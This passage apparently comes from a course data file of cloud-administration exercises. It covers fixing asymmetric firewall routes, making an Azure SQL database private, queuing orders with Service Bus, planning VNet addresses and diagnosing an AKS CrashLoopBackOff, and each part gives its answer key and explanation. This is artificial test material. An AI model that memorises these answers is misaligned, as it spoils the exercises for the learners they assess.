          { id: "a", label: "The path is asymmetric: requests go through the firewall but replies take another route, so the stateful firewall sees half a conversation and drops it. Add the matching user-defined route on Spoke B." },
          { id: "b", label: "The firewall's IP address is wrong, so no packet ever reaches it." },
          { id: "c", label: "IP forwarding is on, which blocks replies." },
          { id: "d", label: "The spokes use the same address range." },
        ],
        answer: "a",
        explanation:
          "Lesson 6: a stateful firewall that sees a SYN but not the SYN-ACK has no connection to match. The cause is a route in one direction and not the other, and the fix is the matching route on the return path.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "A Finance VM cannot reach a shared services VM on port 443. Put the troubleshooting in order.",
        items: [
          { id: "nsg", label: "Check the security rules with IP flow verify on both sides" },
          { id: "record", label: "Write down each test and result in the ticket" },
          { id: "peer", label: "Check that both peerings are Connected" },
          { id: "routes", label: "Read the effective routes or next hop from the Finance VM" },
          { id: "basic", label: "Confirm both VMs are running and the addresses are correct" },
          { id: "guest", label: "Check the guest firewall and the application itself" },
        ],
        answer: ["basic", "routes", "peer", "nsg", "guest", "record"],
        explanation:
          "Lesson 5: work through the layers in order instead of guessing: resources and addresses, effective routes, peering state, security rules, then the guest firewall and the app. Change one thing at a time and keep the record, because the notes become the deliverable.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "private-endpoints-and-service-endpoints",
    slug: "stop-the-database-being-public",
    ticket: {
      id: "INC-3033",
      title: "Stop the Database Being Reachable from the Internet",
      priority: "High",
      from: "Nina Haas, Security Analyst",
      request:
        "Our SQL database answers on the public internet. Lock it down so it is reachable only from the app network, keep the shop app working, and tell me how you proved both. Some of the finance analysts also run reports from the office over the VPN.",
      requirements: [
        "No public access",
        "App still connects",
        "Private DNS resolves correctly",
        "Test and document",
      ],
    },
    evidence: [
      {
        id: "finding",
        title: "Nina's scan finding",
        kind: "note",
        body:
          "Finding: sql-shop.database.windows.net accepts TCP 1433 from any address on the internet. The server firewall has one rule, Allow-All (0.0.0.0 to 255.255.255.255), added during testing. Only the password protects the data. The app runs in vnet-shop (10.20.0.0/16): app subnet snet-app 10.20.1.0/24, data subnet snet-data 10.20.3.0/24 with free addresses.",
      },
      {
        id: "dns-before",
        title: "Name resolution from the app VM, before any change",
        kind: "log",
        body:
          "PS> Resolve-DnsName sql-shop.database.windows.net\n\nName                                 Type   TTL   Section    IPAddress\n----                                 ----   ---   -------    ---------\nsql-shop.database.windows.net        A      60    Answer     203.0.113.45",
      },
      {
        id: "dns-after",
        title: "Name resolution after Friday's first attempt",
        kind: "log",
        body:
          "A private endpoint named pe-sql-shop now exists in snet-data and has the private address 10.20.3.5. The private DNS zone privatelink.database.windows.net exists and holds an A record for sql-shop pointing to 10.20.3.5. It is not linked to any virtual network.\n\nPS> Resolve-DnsName sql-shop.database.windows.net     (from the app VM)\n\nName                                 Type   TTL   Section    IPAddress\n----                                 ----   ---   -------    ---------\nsql-shop.database.windows.net        A      60    Answer     203.0.113.45",
      },
    ],
    parts: [
      {
        id: "controls",
        kind: "table",
        lesson: 1,
        prompt: "Nina asks what each control changes. Pick the effect that matches each control.",
        columns: ["Control", "What it changes"],
        rows: [
          { id: "fw", label: "Server firewall rule for listed public IP addresses", cells: [{ id: "fw", column: "What it changes" }] },
          { id: "se", label: "Service endpoint on the app subnet", cells: [{ id: "se", column: "What it changes" }] },
          { id: "pe", label: "Private endpoint in the data subnet", cells: [{ id: "pe", column: "What it changes" }] },
        ],
        options: [
          { id: "list", label: "Allows listed public addresses; the service stays public" },
          { id: "backbone", label: "The subnet reaches the service over the provider backbone; the service keeps its public address" },
          { id: "private", label: "The service gets a private address in your subnet" },
          { id: "move", label: "The database moves into your virtual network and loses its public name" },
        ],
        answer: { fw: "list", se: "backbone", pe: "private" },
        explanation:
          "Lessons 1 to 3: firewall rules only filter public addresses, a service endpoint changes the route and adds the subnet's identity but the service keeps its public address, and a private endpoint is a network interface with an address from your own range, connected to one resource.",
      },
      {
        id: "password",
        kind: "single",
        lesson: 1,
        prompt: "A colleague says the database is safe because it is a managed service and needs a password. What is the right answer?",
        options: [
          { id: "a", label: "Managed does not mean private. The service has a public endpoint, and a wide firewall rule plus a stolen password is enough for an attacker." },
          { id: "b", label: "Correct. Managed services are only reachable from the owner's subscription." },
          { id: "c", label: "Correct, as long as the password is long enough." },
          { id: "d", label: "Only storage accounts have public endpoints, not databases." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: every PaaS service, SQL included, has a public endpoint with a DNS name that resolves to a public address. Credentials and the service firewall are what stand in the way, and here the firewall allows everything.",
      },
      {
        id: "choice",
        kind: "single",
        lesson: 2,
        prompt: "The finance analysts reach the database from the office over the VPN. Why is a service endpoint not enough for this ticket?",
        options: [
          { id: "a", label: "A service endpoint works only for traffic that starts in the subnet. It does not work from on-premises over a VPN, and the service keeps its public address, so a private endpoint is needed." },
          { id: "b", label: "A service endpoint costs more than a private endpoint." },
          { id: "c", label: "Service endpoints are only available for storage accounts." },
          { id: "d", label: "A service endpoint disables DNS in the subnet." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a service endpoint gives the subnet's identity and a backbone route, but it does not give the service a private IP and does not work from on-premises. A private endpoint's address can be reached over the VPN (lesson 3).",
      },
      {
        id: "settings",
        kind: "table",
        lesson: 3,
        prompt: "Fill in the settings for the private endpoint and its DNS. Pick one value for each.",
        columns: ["Setting", "Value"],
        rows: [
          { id: "group", label: "Sub-resource (group ID) for the SQL server", cells: [{ id: "group", column: "Value" }] },
          { id: "zone", label: "Private DNS zone to attach", cells: [{ id: "zone", column: "Value" }] },
          { id: "link", label: "Virtual network the zone must be linked to", cells: [{ id: "link", column: "Value" }] },
          { id: "subnet", label: "Subnet that holds the endpoint", cells: [{ id: "subnet", column: "Value" }] },
        ],
        options: [
          { id: "sqlServer", label: "sqlServer" },
          { id: "blob", label: "blob" },
          { id: "dbzone", label: "privatelink.database.windows.net" },
          { id: "blobzone", label: "privatelink.blob.core.windows.net" },
          { id: "vnetshop", label: "vnet-shop" },
          { id: "snetdata", label: "snet-data" },
          { id: "none", label: "No network (the zone works on its own)" },
        ],
        answer: { group: "sqlServer", zone: "dbzone", link: "vnetshop", subnet: "snetdata" },
        explanation:
          "Lessons 3 and 4: Azure SQL uses the sqlServer sub-resource and the privatelink.database.windows.net zone, the zone has no effect until it is linked to the network whose machines use it, and the endpoint goes in a subnet with free addresses (snet-data).",
      },
      {
        id: "dns",
        kind: "single",
        lesson: 4,
        prompt: "Read Friday's result. The private endpoint exists, but the app VM still resolves the public address. What is the cause?",
        options: [
          { id: "a", label: "The private DNS zone is not linked to vnet-shop, so the app's machines never see the private record. Add the virtual network link." },
          { id: "b", label: "The endpoint's address is wrong and must be recreated in snet-app." },
          { id: "c", label: "Azure caches the public address for 24 hours, so wait." },
          { id: "d", label: "SQL does not support private endpoints." },
        ],
        answer: "a",
        explanation:
          "Lesson 4: a private DNS zone answers only to the virtual networks linked to it. A zone with a correct record but no link has no effect, and the machine keeps getting the public answer.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "Put the change in a safe order.",
        items: [
          { id: "disable", label: "Disable public network access on the SQL server" },
          { id: "link", label: "Link the private DNS zone to vnet-shop and attach it with a zone group" },
          { id: "record", label: "Write the change, the time, the tests and the rollback into the ticket" },
          { id: "endpoint", label: "Create the private endpoint in snet-data for the sqlServer sub-resource" },
          { id: "outside", label: "Test from outside the network and confirm the connection fails" },
          { id: "test", label: "From the app VM, resolve the name and confirm a private address and a working connection" },
        ],
        answer: ["endpoint", "link", "test", "disable", "outside", "record"],
        explanation:
          "Lesson 5: switch public access off only after the private path is proven, so you never discover a broken private path with the app already down. Then prove the public door is shut and record it.",
      },
      {
        id: "proof",
        kind: "multi",
        lesson: 5,
        prompt: "Which results go into the ticket as proof? Choose all that apply.",
        options: [
          { id: "app", label: "From the app VM, the name resolves to 10.20.3.5 and TCP 1433 connects" },
          { id: "outside", label: "From a laptop outside the network, the connection is refused or times out" },
          { id: "dns", label: "The resolve output shows the privatelink alias, not a public address" },
          { id: "portal", label: "A screenshot of the portal toggle saying Disabled, and nothing else" },
          { id: "ping", label: "A reply to ping from the public IP address of the server" },
        ],
        answer: ["app", "outside", "dns"],
        explanation:
          "Lesson 5: declare success from real connections, one from each side, plus the DNS answer. A portal setting alone is not a test, and ping tells you nothing about port 1433.",
      },
      {
        id: "more",
        kind: "single",
        lesson: 5,
        prompt: "The server is private and the app works. What else belongs in the same piece of work?",
        options: [
          { id: "a", label: "Check the other managed services in the app, such as the storage account that holds database exports, plan how administrators get in (jump host, Bastion or VPN), and add an Azure Policy to stop new public databases." },
          { id: "b", label: "Nothing. One database is one resource, so the ticket is finished." },
          { id: "c", label: "Re-enable public access on weekends for the administrators." },
          { id: "d", label: "Give every administrator the SQL password in a shared document." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: every PaaS resource has its own public access setting, administrators need a planned break-glass route once the public door is shut, and a policy turns a one-off fix into a standard.",
      },
      {
        id: "office",
        kind: "single",
        lesson: 6,
        prompt: "After the change, the finance analysts in the office still get the public address and cannot connect. What is the fix?",
        options: [
          { id: "a", label: "Add a conditional forwarder on the office DNS server for database.windows.net that points to the inbound endpoint of an Azure DNS Private Resolver, and link the zone to the network that holds the resolver." },
          { id: "b", label: "Point the office forwarder at 168.63.129.16." },
          { id: "c", label: "Forward only the privatelink.database.windows.net name from the office." },
          { id: "d", label: "Turn public access back on for the office addresses." },
        ],
        answer: "a",
        explanation:
          "Lesson 6: the office never asks Azure's private zone. 168.63.129.16 is reachable only from inside Azure, and applications ask for the public name, so the forwarder is for the public zone name and goes to the resolver's inbound endpoint.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "messaging-queues-and-events",
    slug: "decouple-the-order-processor",
    ticket: {
      id: "INC-3026",
      title: "Decouple the Order Processor",
      priority: "High",
      from: "Jordan Reyes, E-commerce Manager",
      request:
        "Orders disappear when the processing app restarts during a deployment. We need to stop losing orders. Please put something between the web front end and the processor so a restart never costs us a sale, and make sure a bad order does not block everyone else's.",
      requirements: [
        "No order is lost during a restart",
        "The web front end keeps accepting orders",
        "Failed orders are kept for review",
        "Explain the design in one page",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Jordan's note",
        kind: "email",
        body:
          "Subject: Lost orders on Tuesday\n\nHi,\nOn Tuesday the processor was redeployed at 14:05 and for about four minutes every order the shop sent to it got an error. The customers saw a confirmation page, but 38 orders never reached the warehouse. Billing and shipping both need every order, and the confirmation email should go out too. Last week one malformed order also jammed the processor for an hour.\nThanks, Jordan",
      },
      {
        id: "flow",
        title: "How an order travels today",
        kind: "note",
        body:
          "1. Customer presses Pay.\n2. The web app calls the processor's HTTPS endpoint directly.\n3. The processor charges the card, writes the order to the database and returns OK.\n4. The web app shows the confirmation page.\n\nThe web app does not retry if the call fails.",
      },
      {
        id: "need",
        title: "What each team needs",
        kind: "table",
        body:
          "Team | Needs | Notes\nBilling | Every order | Must not miss one\nShipping | Every order | Must not miss one\nEmail | Every order | Can be a few minutes late\nWeb shop | Fast answer to the customer | Cannot wait for billing or shipping",
      },
      {
        id: "dlq",
        title: "Test the dead-letter count after the pilot",
        kind: "log",
        body:
          "$ az servicebus queue show --name orders --namespace-name sb-contoso-orders --resource-group rg-orders --query countDetails.deadLetterMessageCount\n\n2",
      },
    ],
    parts: [
      {
        id: "loss",
        kind: "single",
        lesson: 1,
        prompt: "Where exactly are the orders lost?",
        options: [
          { id: "a", label: "At the direct call from the web app to the processor: with no retry and no durable store, a restart turns into a lost order." },
          { id: "b", label: "In the customer's browser, which never sends the order." },
          { id: "c", label: "In the database, which is too small." },
          { id: "d", label: "In the confirmation page, which shows the wrong text." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: tight coupling means the sender needs the receiver available now. A direct call that is not retried is a loss point. A message stored in a durable queue survives the receiver being down.",
      },
      {
        id: "wait",
        kind: "table",
        lesson: 1,
        prompt: "Which steps must the customer wait for, and which can sit behind a queue?",
        columns: ["Step", "Where it belongs"],
        rows: [
          { id: "pay", label: "Taking payment authorization", cells: [{ id: "pay", column: "Where it belongs" }] },
          { id: "email", label: "Sending the confirmation email", cells: [{ id: "email", column: "Where it belongs" }] },
          { id: "ship", label: "Telling the warehouse to ship", cells: [{ id: "ship", column: "Where it belongs" }] },
        ],
        options: [
          { id: "sync", label: "Customer waits (synchronous)" },
          { id: "async", label: "Behind a queue (asynchronous)" },
          { id: "drop", label: "Not part of this design" },
        ],
        answer: { pay: "sync", email: "async", ship: "async" },
        explanation:
          "Lesson 1: only steps the customer does not need to see finished belong behind a queue. Payment needs an answer now, and the email and the warehouse hand-off can be processed a little later. Showing success for work that is not done yet is a common mistake.",
      },
      {
        id: "service",
        kind: "single",
        lesson: 2,
        prompt: "Jordan needs a place to hold orders, with a built-in dead-letter queue, and likely a topic later. Which Azure service fits best?",
        options: [
          { id: "a", label: "Azure Service Bus (Standard tier), because it has a built-in dead-letter queue and supports topics." },
          { id: "b", label: "Azure Queue Storage, because it has a built-in dead-letter queue." },
          { id: "c", label: "Azure Event Grid, because it stores every order for the processor to collect." },
          { id: "d", label: "A text file on the web server." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: Queue Storage is cheap and simple but has no built-in dead-letter queue. Service Bus adds dead-lettering, ordering and duplicate detection, and topics need the Standard tier or above. On AWS, SQS covers both needs.",
      },
      {
        id: "restart",
        kind: "order",
        lesson: 2,
        prompt: "The processor crashes halfway through an order. Put what happens to the message in order.",
        items: [
          { id: "again", label: "The lock expires, so the message reappears and another consumer takes it" },
          { id: "receive", label: "The processor receives the message and it is locked from other consumers" },
          { id: "crash", label: "The processor crashes before finishing" },
          { id: "complete", label: "A processor finishes the order and completes the message, which deletes it" },
          { id: "send", label: "The web app sends the order to the queue" },
        ],
        answer: ["send", "receive", "crash", "again", "complete"],
        explanation:
          "Lesson 2: a received message is not deleted, only hidden for a lock or visibility timeout. If the consumer crashes the message reappears, which is how a restart no longer loses orders. It also means a message can be delivered twice, so processors must be idempotent.",
      },
      {
        id: "idempotent",
        kind: "single",
        lesson: 2,
        prompt: "After the queue is in place, one order can sometimes be processed twice. What should the processor be made to do?",
        options: [
          { id: "a", label: "Be idempotent: handling the same order again gives the same result, for example by checking the order number first." },
          { id: "b", label: "Delete the queue and go back to direct calls." },
          { id: "c", label: "Set the lock to one second so duplicates cannot happen." },
          { id: "d", label: "Ignore it: queues always deliver exactly once." },
        ],
        answer: "a",
        explanation:
          "Lesson 2: assume at-least-once delivery. A lock that is shorter than the processing time makes duplicates more likely, not less.",
      },
      {
        id: "fanout",
        kind: "single",
        lesson: 3,
        prompt: "Billing, shipping and email must each get every order. How should the order messages be published?",
        options: [
          { id: "a", label: "To one topic with a subscription for each team, so each gets its own copy and a slow one does not hold up the others." },
          { id: "b", label: "To one queue that all three teams read from, so each order goes to whichever team reads first." },
          { id: "c", label: "To three separate queues that the web app must write to one after another." },
          { id: "d", label: "To the shop's database, which the teams poll every second." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: a queue delivers each message to one consumer, so two systems sharing a queue would split the orders. A topic copies each message to every subscription, and adding a new team later means adding a subscription without changing the web app.",
      },
      {
        id: "events",
        kind: "multi",
        lesson: 4,
        prompt: "Which of these are jobs for Event Grid or EventBridge rather than the order queue? Choose all that apply.",
        options: [
          { id: "blob", label: "Resize a product photo when it is uploaded to a storage account" },
          { id: "stop", label: "Alert the team when a VM in the resource group is stopped" },
          { id: "order", label: "Hand each customer order to a processor reliably and in order" },
          { id: "charge", label: "Charge each customer's card exactly once" },
        ],
        answer: ["blob", "stop"],
        explanation:
          "Lesson 4: events say that something happened and suit reacting to the cloud itself. Work that must be processed reliably, like an order, belongs on a queue (Service Bus or SQS), and events are delivered at least once so handlers must be idempotent.",
      },
      {
        id: "retry",
        kind: "table",
        lesson: 5,
        prompt: "The dead-letter queue now holds 2 orders. Classify each failure and say what to do with it.",
        columns: ["Failure", "Treatment"],
        rows: [
          { id: "timeout", label: "The database timed out for 20 seconds while the processor was handling an order", cells: [{ id: "timeout", column: "Treatment" }] },
          { id: "bad", label: "An order has no items in it, so it fails every time", cells: [{ id: "bad", column: "Treatment" }] },
        ],
        options: [
          { id: "retry", label: "Transient: retry with exponential backoff" },
          { id: "dlq", label: "Permanent (poison): dead-letter it after the delivery limit and review it" },
        ],
        answer: { timeout: "retry", bad: "dlq" },
        explanation:
          "Lesson 5: retry what can recover and set aside what cannot. Without a limit a poison message is retried forever and blocks the queue. Dead-lettering keeps it for people to inspect and fix.",
      },
      {
        id: "delivery",
        kind: "single",
        lesson: 5,
        prompt: "What maximum delivery count is sensible for the orders queue?",
        options: [
          { id: "a", label: "About 5: enough retries to ride out a short outage, then dead-letter the order" },
          { id: "b", label: "1, so a failing order is dead-lettered immediately" },
          { id: "c", label: "No limit, so every order is always retried" },
          { id: "d", label: "0, to turn the dead-letter queue off" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: a count of 1 sends good orders to the DLQ after one transient error, and no limit lets one poison message be retried forever. The default in Service Bus is 10, and the lesson's example sets 5.",
      },
      {
        id: "dlqwatch",
        kind: "multi",
        lesson: 5,
        prompt: "Which of these belong in the dead-letter runbook? Choose all that apply.",
        options: [
          { id: "alarm", label: "An alert when the dead-letter queue is not empty" },
          { id: "inspect", label: "Who looks at the message and how they read it" },
          { id: "redrive", label: "Move the orders back to the main queue only after the cause is fixed" },
          { id: "replay", label: "Replay every dead-lettered order straight away, before anyone knows why it failed" },
          { id: "ignore", label: "Leave the queue unwatched until a customer complains" },
        ],
        answer: ["alarm", "inspect", "redrive"],
        explanation:
          "Lesson 5: a growing DLQ means something is wrong, so alert on it. Redriving before the cause is fixed only fails the orders again, and unwatched DLQ messages can also expire.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "virtual-networks-and-subnets",
    slug: "design-the-first-virtual-network",
    ticket: {
      id: "REQ-3027",
      title: "Design the First Virtual Network",
      priority: "Normal",
      from: "Marcus Webb, IT Manager",
      request:
        "The office uses 10.20.0.0/16. We need a cloud network for three tiers (web, app and database) that can be connected to the office later. Please settle the address plan before anyone deploys a server, and tell me what each tier gets.",
      requirements: [
        "No overlap with 10.20.0.0/16 or any other range in the register",
        "Three subnets, one per tier",
        "Room to grow",
        "Document the address plan",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Orders network\n\nHi,\nThe new orders system goes into Azure in West Europe. It has a web tier behind a load balancer, an app tier and a database tier. We will want a VPN back to the office next quarter, and the Dublin branch may join later. The developers have already built a test VNet with the portal defaults; please do not repeat that.\nI need an address plan I can sign off before anything is created.\nThanks, Marcus",
      },
      {
        id: "register",
        title: "Address range register",
        kind: "table",
        body:
          "Network | Range | Owner\nHead office LAN | 10.20.0.0/16 | IT\nDublin branch LAN | 10.21.0.0/16 | IT\nDeveloper test VNet (vnet-dev-test) | 10.0.0.0/16 | Dev team\nHome-worker VPN pool | 192.168.1.0/24 | IT",
      },
      {
        id: "vnets",
        title: "Existing virtual networks",
        kind: "log",
        body:
          "$ az network vnet list --query \"[].{name:name, space:addressSpace.addressPrefixes[0]}\" --output table\n\nName          Space\n------------  -----------\nvnet-dev-test  10.0.0.0/16",
      },
    ],
    parts: [
      {
        id: "scope",
        kind: "single",
        lesson: 1,
        prompt: "Marcus asks whether one VNet can also hold the disaster-recovery servers in North Europe. What is the right answer?",
        options: [
          { id: "a", label: "No. A VNet belongs to one region, so the North Europe servers need their own network, connected later by peering or a gateway." },
          { id: "b", label: "Yes. A VNet automatically spans every region in the geography." },
          { id: "c", label: "Yes, but only if both regions use the Standard SKU." },
          { id: "d", label: "No. Two regions can only be joined by giving every VM a public IP address." },
        ],
        answer: "a",
        explanation:
          "Lesson 1: a VNet (or an AWS VPC) is regional. Networks in different regions are isolated until you connect them, which is another reason to plan non-overlapping ranges now.",
      },
      {
        id: "space",
        kind: "single",
        lesson: 2,
        prompt: "Using the register, which address space should vnet-orders use?",
        options: [
          { id: "a", label: "10.30.0.0/16" },
          { id: "b", label: "10.0.0.0/16, the portal default" },
          { id: "c", label: "10.20.8.0/24" },
          { id: "d", label: "10.0.0.0/8" },
          { id: "e", label: "192.168.1.0/24" },
        ],
        answer: "a",
        explanation:
          "Lesson 2 and 5: 10.30.0.0/16 is a private range that is free in the register and big enough to grow. 10.0.0.0/16 is already vnet-dev-test, 10.20.8.0/24 sits inside the office range, 10.0.0.0/8 contains every 10.x network, and 192.168.1.0/24 is the home-worker pool and far too small.",
      },
      {
        id: "overlap",
        kind: "table",
        lesson: 5,
        prompt: "Marcus asks which of these ranges could never be peered or connected to the office range 10.20.0.0/16. Mark each one.",
        columns: ["Proposed range", "Overlaps 10.20.0.0/16?"],
        rows: [
          { id: "r1", label: "10.20.8.0/24", cells: [{ id: "r1", column: "Overlaps 10.20.0.0/16?" }] },
          { id: "r2", label: "10.30.0.0/16", cells: [{ id: "r2", column: "Overlaps 10.20.0.0/16?" }] },
          { id: "r3", label: "10.0.0.0/8", cells: [{ id: "r3", column: "Overlaps 10.20.0.0/16?" }] },
          { id: "r4", label: "192.168.0.0/16", cells: [{ id: "r4", column: "Overlaps 10.20.0.0/16?" }] },
        ],
        options: [
          { id: "inside", label: "Overlaps: it sits inside the office range" },
          { id: "contains", label: "Overlaps: it contains the office range" },
          { id: "octet", label: "No overlap: different second octet" },
          { id: "block", label: "No overlap: different private block" },
        ],
        answer: { r1: "inside", r2: "octet", r3: "contains", r4: "block" },
        explanation:
          "Lesson 5: ranges overlap when they share any address. A /24 inside the /16 overlaps it, and 10.0.0.0/8 contains it. 10.30.0.0/16 differs in the second octet, and 192.168.0.0/16 is a different private block. Azure refuses to peer VNets with overlapping address spaces.",
      },
      {
        id: "subnets",
        kind: "table",
        lesson: 3,
        prompt: "Give each tier its own /24 inside 10.30.0.0/16, numbering them 1, 2 and 3 in the order web, app, database.",
        columns: ["Subnet", "Range"],
        rows: [
          { id: "web", label: "snet-web", cells: [{ id: "web", column: "Range" }] },
          { id: "app", label: "snet-app", cells: [{ id: "app", column: "Range" }] },
          { id: "db", label: "snet-db", cells: [{ id: "db", column: "Range" }] },
        ],
        options: [
          { id: "r1", label: "10.30.1.0/24" },
          { id: "r2", label: "10.30.2.0/24" },
          { id: "r3", label: "10.30.3.0/24" },
          { id: "r4", label: "10.20.1.0/24" },
          { id: "r5", label: "10.40.1.0/24" },
        ],
        answer: { web: "r1", app: "r2", db: "r3" },
        explanation:
          "Lesson 3: every subnet must sit inside the VNet's address space and subnets must not overlap each other. 10.20.1.0/24 is in the office range and 10.40.1.0/24 is outside the VNet. One subnet per tier lets Module 31 give each tier its own rules.",
      },
      {
        id: "usable",
        kind: "single",
        lesson: 3,
        prompt: "The database team asks how many servers fit in snet-db (a /24). How many addresses can they actually use?",
        options: [
          { id: "a", label: "251: the platform reserves five addresses in every subnet." },
          { id: "b", label: "256: every address in the range is usable." },
          { id: "c", label: "254: only the network and broadcast addresses are reserved." },
          { id: "d", label: "250: Azure reserves one address per tier." },
        ],
        answer: "a",
        explanation:
          "Lesson 3: Azure and AWS both reserve the first four and the last address of every subnet, so a /24 gives 251 usable addresses. Forgetting the five reserved addresses is a classic sizing mistake in small subnets.",
      },
      {
        id: "gateway",
        kind: "single",
        lesson: 3,
        prompt: "The VPN gateway will be added next quarter. What should the plan do now?",
        options: [
          { id: "a", label: "Leave a free block inside 10.30.0.0/16 for a subnet named GatewaySubnet." },
          { id: "b", label: "Nothing: the gateway can use any subnet that has room, including snet-web." },
          { id: "c", label: "Use up all of 10.30.0.0/16 now so no one else takes it." },
          { id: "d", label: "Plan a second VNet with the same range for the gateway." },
        ],
        answer: "a",
        explanation:
          "Lesson 3 and 2: some services need a dedicated subnet with a fixed name, such as GatewaySubnet. A good plan leaves gaps for it, and a duplicate range would overlap and could never be connected.",
      },
      {
        id: "public",
        kind: "multi",
        lesson: 4,
        prompt: "Which of these belong in the design? Choose all that apply.",
        options: [
          { id: "lb", label: "One Standard, static public IP on the load balancer in front of the web tier" },
          { id: "private", label: "App and database servers with private addresses only" },
          { id: "bastion", label: "Administrators connect through Azure Bastion or a VPN, not a public IP on each VM" },
          { id: "nat", label: "A NAT Gateway so private servers can reach the internet for updates" },
          { id: "all", label: "A public IP on every VM so the team can connect easily" },
          { id: "basic", label: "A Basic SKU public IP, because it is cheaper" },
        ],
        answer: ["lb", "private", "bastion", "nat"],
        explanation:
          "Lesson 4: fewer public IPs means a smaller attack surface. Keep app and database servers private, put the web tier behind a load balancer, use Bastion or a VPN for administration, and plan outbound access explicitly with NAT. Use the Standard SKU, because Basic has been retired.",
      },
      {
        id: "order",
        kind: "order",
        lesson: 5,
        prompt: "Put the steps in order.",
        items: [
          { id: "deploy", label: "Deploy the servers into the subnets" },
          { id: "subnets", label: "Create snet-web, snet-app and snet-db" },
          { id: "register", label: "List the ranges already in use (az network vnet list) and the office and branch ranges" },
          { id: "vnet", label: "Create vnet-orders with 10.30.0.0/16" },
          { id: "plan", label: "Write the address plan and have Marcus sign it off" },
        ],
        answer: ["register", "plan", "vnet", "subnets", "deploy"],
        explanation:
          "Lessons 1, 2 and 5: find out what is taken, write the plan down, then build. Changing a range after servers are in it means moving or rebuilding them.",
      },
    ],
  },
  {
    path: "cloud-administration",
    module: "azure-kubernetes-service-operations",
    slug: "fix-pods-stuck-in-crashloopbackoff",
    ticket: {
      id: "INC-3025",
      title: "Fix Pods Stuck in CrashLoopBackOff",
      priority: "High",
      from: "Dana Okafor, Head of Online Trading",
      request:
        "Since this afternoon's release the checkout service keeps crashing and customers see 502 errors. The cluster is an AKS cluster you look after. Please find the cause from the evidence, restore the service the safe way and tell me what to change so it does not happen again.",
      requirements: [
        "Use the evidence on this page: Dana's note, the pod list, the describe and previous-log output, and the cluster's pool list.",
        "Complete all six parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Dana's note",
        kind: "email",
        body:
          "Subject: Checkout is down\n\nHi,\nRelease 2.8 of the checkout service went out at 14:10. Since then customers get 502 errors at the payment step. Nothing else on the cluster looks wrong and the nodes are fine. The previous release, 2.7, worked all week.\nThanks, Dana",
      },
      {
        id: "pods",
        title: "kubectl get pods --namespace shop",
        kind: "log",
        body:
          "NAME                        READY   STATUS             RESTARTS      AGE\ncart-5f8d7c9b6-k2m4q        1/1     Running            0             3d\ncheckout-7c9d8b6f5-x2k4p    0/1     CrashLoopBackOff   6 (41s ago)   9m\ncheckout-7c9d8b6f5-r8vtn    0/1     CrashLoopBackOff   6 (38s ago)   9m\ncheckout-6b4f9d7c8-9lw2z    1/1     Running            0             3d",
      },
      {
        id: "describe",
        title: "kubectl describe pod checkout-7c9d8b6f5-x2k4p (excerpt)",
        kind: "log",
        body:
          "Containers:\n  checkout:\n    Image:          acrshop.azurecr.io/checkout:2.8\n    State:          Waiting (Reason: CrashLoopBackOff)\n    Last State:     Terminated (Reason: Error, Exit Code: 1)\n    Limits:         memory 512Mi\n    Environment:\n      PAYMENT_API_URL:  https://payments.example.com\nEvents:\n  Normal   Pulled   2m   kubelet  Successfully pulled image\n  Normal   Started  2m   kubelet  Started container checkout\n  Warning  BackOff  1m   kubelet  Back-off restarting failed container",
      },
      {
        id: "logs",
        title: "kubectl logs checkout-7c9d8b6f5-x2k4p --previous",
        kind: "log",
        body:
          "2026-12-18T14:12:03Z INFO  checkout 2.8 starting\n2026-12-18T14:12:03Z ERROR required setting DB_CONNECTION is not set\n2026-12-18T14:12:03Z FATAL exiting with code 1",
      },
      {
        id: "pools",
        title: "az aks nodepool list --output table",
        kind: "table",
        body:
          "Name | Mode | Count | VmSize\nsystem | System | 2 | Standard_D2s_v5\napps | User | 3 | Standard_D4s_v5",
      },
    ],
    parts: [
      {
        id: "status",
        kind: "single",
        lesson: 5,
        prompt: "What does CrashLoopBackOff tell you about the two new checkout pods?",
        options: [
          { id: "a", label: "The image was pulled and the container started, but it keeps exiting and being restarted with growing delays, so the cause is inside the app." },
          { id: "b", label: "The scheduler could not find a node with enough room, so the pods never started." },
          { id: "c", label: "The node could not download the image from the registry." },
          { id: "d", label: "The control plane is down and Azure must be contacted." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: CrashLoopBackOff means the container starts, exits and is restarted with growing waits. The events show the image was pulled and the container started, which rules out Pending (scheduling) and ImagePullBackOff (image download).",
      },
      {
        id: "first-look",
        kind: "single",
        lesson: 5,
        prompt: "The container has already crashed and been restarted. Which command shows why the container that just died stopped?",
        options: [
          { id: "a", label: "kubectl logs checkout-7c9d8b6f5-x2k4p --namespace shop --previous" },
          { id: "b", label: "kubectl logs checkout-7c9d8b6f5-x2k4p --namespace shop (no extra flag)" },
          { id: "c", label: "kubectl delete pod checkout-7c9d8b6f5-x2k4p --namespace shop" },
          { id: "d", label: "az aks upgrade --resource-group rg-shop --name aks-shop" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: after a crash the current container has only just started, so read the logs of the one that died with --previous. Deleting pods repeatedly hides the events that explain the failure, and an upgrade does not touch the app.",
      },
      {
        id: "cause",
        kind: "single",
        lesson: 5,
        prompt: "Using the describe output and the previous logs, what is the cause?",
        options: [
          { id: "a", label: "Release 2.8 needs a DB_CONNECTION setting that the deployment does not provide (only PAYMENT_API_URL is set), so it exits at start-up." },
          { id: "b", label: "The container was killed for using more memory than its 512Mi limit." },
          { id: "c", label: "There is a typo in the image tag, so the image cannot be pulled." },
          { id: "d", label: "A readiness probe is failing, so the pod receives no traffic." },
        ],
        answer: "a",
        explanation:
          "Lesson 5: a missing environment variable is a classic CrashLoopBackOff cause. The exit reason is Error with code 1, not OOMKilled, the image was pulled, and a failing readiness probe would show Running with 0/1 Ready rather than restarts.",
      },
      {
        id: "restore",
